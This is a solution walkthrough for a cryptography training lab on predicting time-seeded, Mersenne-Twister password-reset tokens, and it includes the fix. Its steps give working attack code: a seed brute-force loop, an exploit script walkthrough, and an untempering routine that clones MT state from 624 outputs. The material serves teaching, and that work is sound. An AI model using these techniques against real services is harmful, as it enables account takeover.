# Solution — Lab 05.5 Predictable randomness → predict a password-reset token

> **Spoiler warning.** Full answer below; try LAB.md's hints first.
> **Time to follow along:** 25-40 minutes.
> **Where to run it:** every command runs from the lab directory, `modules/05-applied-cryptography/labs/weak-token`. Pure Python 3 stdlib. Same on Linux, macOS and `make lab-shell`.
> Tokens for a *fixed* seed (like `1700000321`) are identical on every machine running CPython 3; tokens from `secrets` or the current time will differ from what you see here.

---

## 1. The bug in one paragraph

`vulnerable/token_service.py` generates password-reset tokens with `rng = random.Random(issued_at)` where `issued_at = int(time.time())` (line marked `# BUG: predictable seed, non-CSPRNG`), then takes `rng.getrandbits(128)`. Two independent mistakes: (1) Python's `random` is a **Mersenne Twister**, a statistical PRNG whose output is a deterministic function of its seed and whose internal state can be rebuilt from its outputs; (2) the seed is the **current Unix second**, so if the attacker knows roughly when the victim clicked "forgot password", there are only a few hundred possible seeds. The attacker replays each candidate seed, regenerates the token, and takes over the account. The token "has 128 bits" but only about 9-12 bits of real unpredictability.

## 2. Background you need

Module README **5. Randomness** (`../../README.md`).

```
 vulnerable:  seed = int(time.time())  ──►  MT19937  ──►  getrandbits(128)  ──►  token
                    ^ guessable                ^ deterministic
              (attacker knows the request time within minutes)

 attacker:    for s in [T-300 .. T+300]:  Random(s).getrandbits(128) == token ?
              600 tries, microseconds each

 patched:     OS CSPRNG (getrandom/urandom)  ──►  secrets.token_hex(16)  ──►  token
              no seed, no recoverable state, 2^128 possibilities
```

| Generator | Use for security? |
|---|---|
| `random`, `numpy.random`, `Math.random()`, `rand()`, `mt19937` | **No.** Predictable. |
| `secrets`, `os.urandom`, `random.SystemRandom`, `crypto.randomBytes`, `SecureRandom`, `getrandom(2)` | Yes. |

## 3. Step-by-step walkthrough

### Step 1 — Same seed, same token

```bash
# dir: modules/05-applied-cryptography/labs/weak-token
python3 -c "
import sys; sys.path.insert(0,'vulnerable'); import token_service as t
print(t.issue_token(when=1_700_000_321)); print(t.issue_token(when=1_700_000_321)); print(t.issue_token(when=1_700_000_322))
print(t.issue_token())"
```

```
('96dfd2e74eb19bace7233231bb0da9f8', 1700000321)
('96dfd2e74eb19bace7233231bb0da9f8', 1700000321)
('a978a159a0d2d78f79a3b710339a54dd', 1700000322)
('125b3759a05f7879bf2dce3f50ef84b7', 1798057536)
```

**What it means:** two reset requests in the same second get the **same** token (already a bug: two users requesting resets at once share a token). The token looks random, but it is a pure function of the second. The last line is "now"; your seed and token will differ.

Compare with the patched service:

```bash
# dir: modules/05-applied-cryptography/labs/weak-token
python3 -c "
import sys; sys.path.insert(0,'patched'); import token_service as t
print(t.issue_token(when=1_700_000_321)); print(t.issue_token(when=1_700_000_321))"
```

```
('7b56c40cc9c1393baa3c4bf009b70d6a', 1700000321)
('8eaecea70872aba2e83dcfba9d51e949', 1700000321)
```

Same `when`, different tokens. `issued_at` is still returned (to keep the interface) but no longer feeds the token.

### Step 2 — Predict a token issued "just now"

Pretend you triggered a reset for the victim's email and want to guess the token the server just mailed them. You know it happened within the last hour.

```bash
# dir: modules/05-applied-cryptography/labs/weak-token
python3 - <<'EOF'
import sys, time, random; sys.path.insert(0, 'vulnerable'); import token_service as t
tok, issued = t.issue_token()   # the server issues the victim's token "now"
now = int(time.time()); tries = 0
for g in range(now - 3600, now + 1):
    tries += 1
    if f"{random.Random(g).getrandbits(128):032x}" == tok: print("found after", tries, "tries, seed", g); break
EOF
```

```
found after 3601 tries, seed 1798057536
```

A full hour's window (3,601 seeds) takes a fraction of a second. The attacker scans from the oldest second, so "found after 3601" means it was the very last (current) second. In a real attack the attacker generates the 3,601 candidates offline (instant) and then submits them to `/reset?token=...` until one works; a few thousand requests is easy without rate limiting.

### Step 3 — Run the provided exploit

```bash
# dir: modules/05-applied-cryptography/labs/weak-token
python3 exploit/attack.py vulnerable; echo rc=$?
python3 exploit/attack.py patched; echo rc=$?
```

```
[vulnerable] predicted token at second 1700000321: 96dfd2e74eb19bace7233231bb0da9f8
EXPLOIT SUCCEEDED: reset token predicted from the time-based seed
rc=0
[patched] searched 600 seconds, no match
EXPLOIT FAILED: token is not predictable from the clock (CSPRNG)
rc=1
```

The predicted token `96dfd2e7...` matches Step 1's output for seed `1700000321` exactly.

### Step 4 — (Stretch) Even a "good" seed doesn't save Mersenne Twister

Fixing only the seed (e.g. `random.Random()` with no argument seeds from the OS) is not enough. MT's state is 624 32-bit words, and each output is just a reversible scramble ("tempering") of one state word. See 624 outputs, undo the tempering, and you have a clone:

```bash
# dir: modules/05-applied-cryptography/labs/weak-token
python3 - <<'EOF'
import random
def untemper(y):
    y ^= y >> 18
    y ^= (y << 15) & 0xefc60000
    t = y
    for _ in range(5): t = y ^ ((t << 7) & 0x9d2c5680)
    y = t
    t = y
    for _ in range(2): t = y ^ (t >> 11)
    return t & 0xffffffff
victim = random.Random()   # seeded from OS entropy: seed is NOT guessable
leaked = [victim.getrandbits(32) for _ in range(624)]
clone = random.Random(); clone.setstate((3, tuple(untemper(x) for x in leaked) + (624,), None))
print("next victim token:", f"{victim.getrandbits(128):032x}")
print("clone prediction: ", f"{clone.getrandbits(128):032x}")
EOF
```

```
next victim token: 57f414e53262532fa93d2d82cbc8ab4b
clone prediction:  57f414e53262532fa93d2d82cbc8ab4b
```

If a service exposes MT output anywhere (a "random" request ID, a CAPTCHA seed, 156 previous 128-bit tokens), the attacker can predict every future token. That's why the fix is "use a CSPRNG", not "seed better".

```
 MT state (624 words) ──twist──► state' ──temper──► output_0, output_1, ... output_623
                                                   ▲
                       untemper (invertible) ──────┘   => state' recovered => predict all future outputs
```

## 4. The exploit, explained line by line

File: `exploit/attack.py`.

```python
    victim_second = 1_700_000_321
    victim_token, _ = svc.issue_token(when=victim_second)
```
Simulates the victim's reset at a second the attacker doesn't know exactly. Fixing it makes the test deterministic.

```python
    window = range(victim_second - 300, victim_second + 300)
```
The attacker's knowledge: "within 5 minutes either side" (e.g. from the email's `Date:` header, or because they triggered the reset themselves).

```python
    for guess in window:
        rng = random.Random(guess)                 # replicate the vulnerable PRNG
        candidate = f"{rng.getrandbits(128):032x}"
```
Re-run the server's exact algorithm with each candidate seed. The attacker only needs the source code or a guess of the stack (Python `random` is a very common default).

```python
        if svc.check_token(candidate, victim_token):
            ...
            print("EXPLOIT SUCCEEDED: reset token predicted from the time-based seed")
```
`check_token` stands in for submitting the token to the reset endpoint. Against the patched service no candidate matches, and the loop ends after 600 tries.

## 5. The fix, explained

```diff
-import random
+import secrets
 import time

 def issue_token(when=None):
     issued_at = int(when if when is not None else time.time())
-    rng = random.Random(issued_at)           # BUG: predictable seed, non-CSPRNG
-    token = rng.getrandbits(128)
-    return f"{token:032x}", issued_at
+    return secrets.token_hex(16), issued_at       # 128 bits from the OS CSPRNG

 def check_token(user_token: str, real_token: str) -> bool:
-    return user_token == real_token
+    import hmac
+    return hmac.compare_digest(user_token, real_token)
```

| Change | Why it closes the hole |
|---|---|
| `random.Random(time)` → `secrets.token_hex(16)` | `secrets` reads the OS CSPRNG (`getrandom(2)` / `/dev/urandom`). No seed to guess, no state derivable from outputs. 128 bits of real entropy → 2^128 guesses. |
| `issued_at` no longer used for the token | The clock is public information; it must never be a source of secrecy. |
| `==` → `hmac.compare_digest` | Bonus hardening: avoids the timing leak from lab 05.4 when checking the submitted token. |

**What it still does NOT cover:**
- **Token lifecycle.** Tokens must be single-use, expire quickly (e.g. 15-60 min), and be bound to the account they were issued for. The lab has none of that.
- **Storage.** Store a hash of the token server-side, so a DB leak doesn't hand out live reset links.
- **Leakage.** Tokens in URLs leak via `Referer`, logs, browser history and link-preview bots.
- **Online guessing.** Not a concern at 128 bits, but rate-limit the reset endpoint anyway (it also limits email bombing).
- **Early-boot entropy.** On some VMs/containers the kernel pool may be poorly seeded at boot; Python's `secrets` uses `getrandom`, which blocks until seeded.

## 6. Verify

```bash
# dir: modules/05-applied-cryptography/labs/weak-token
bash test.sh; echo rc=$?
```

```
== vulnerable ==
[vulnerable] predicted token at second 1700000321: 96dfd2e74eb19bace7233231bb0da9f8
EXPLOIT SUCCEEDED: reset token predicted from the time-based seed
== patched ==
  [patched] searched 600 seconds, no match
  EXPLOIT FAILED: token is not predictable from the clock (CSPRNG)
PASS
rc=0
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Your regenerated token never matches | Using `random.seed()` + module-level `random.getrandbits` after other calls consumed outputs | Create a fresh `random.Random(seed)` per guess, and call `getrandbits(128)` first, like the server |
| Matches locally, not against a "real" server | Server uses a different seed source (ms, PID) or different RNG call order | Read the source; try `time.time()*1000`, PID ranges, etc. |
| Formatting mismatch (missing leading zeros) | `hex()` drops leading zeros | Use `f"{x:032x}"` exactly like the service |
| "I switched to `random.Random()` with no seed, fixed?" | Still MT: state recoverable from 624 outputs (Step 4) | Use `secrets` / `os.urandom` / `random.SystemRandom` |
| Step 4 clone predicts wrong values | Didn't untemper, or used fewer than 624 outputs | Collect exactly 624 consecutive 32-bit outputs and untemper each |

## 8. Check your understanding

<details><summary>1. How many bits of entropy does the vulnerable token really have if the attacker knows the time within ±5 minutes?</summary>

600 possible seeds ≈ log2(600) ≈ 9.2 bits, regardless of the token being 128 bits long. Entropy comes from the seed, not the output length.
</details>

<details><summary>2. Would seeding with <code>time.time_ns()</code> fix it?</summary>

No. It widens the search (nanoseconds within a few minutes ≈ 2^38, feasible offline, and real clocks have coarser granularity), and MT's state is still recoverable from outputs. The generator itself must be a CSPRNG.
</details>

<details><summary>3. Why is <code>random.SystemRandom()</code> acceptable but <code>random.Random()</code> not?</summary>

`SystemRandom` draws every value from `os.urandom` (the OS CSPRNG) and has no internal state to recover. `Random()` only uses OS entropy for the initial seed, then generates outputs with Mersenne Twister, which is invertible.
</details>

<details><summary>4. Besides reset tokens, list four values that must come from a CSPRNG.</summary>

Session IDs, API keys, CSRF tokens, encryption keys, IVs/nonces, password salts, OTP secrets, OAuth `state`/PKCE verifiers.
</details>

<details><summary>5. The patched token is unpredictable. Name two remaining ways an attacker could still steal a reset token.</summary>

Reading it from logs or the `Referer` header (token in URL); a long expiry plus access to the victim's mailbox; the token not being bound to the account; the token not being invalidated after use.
</details>
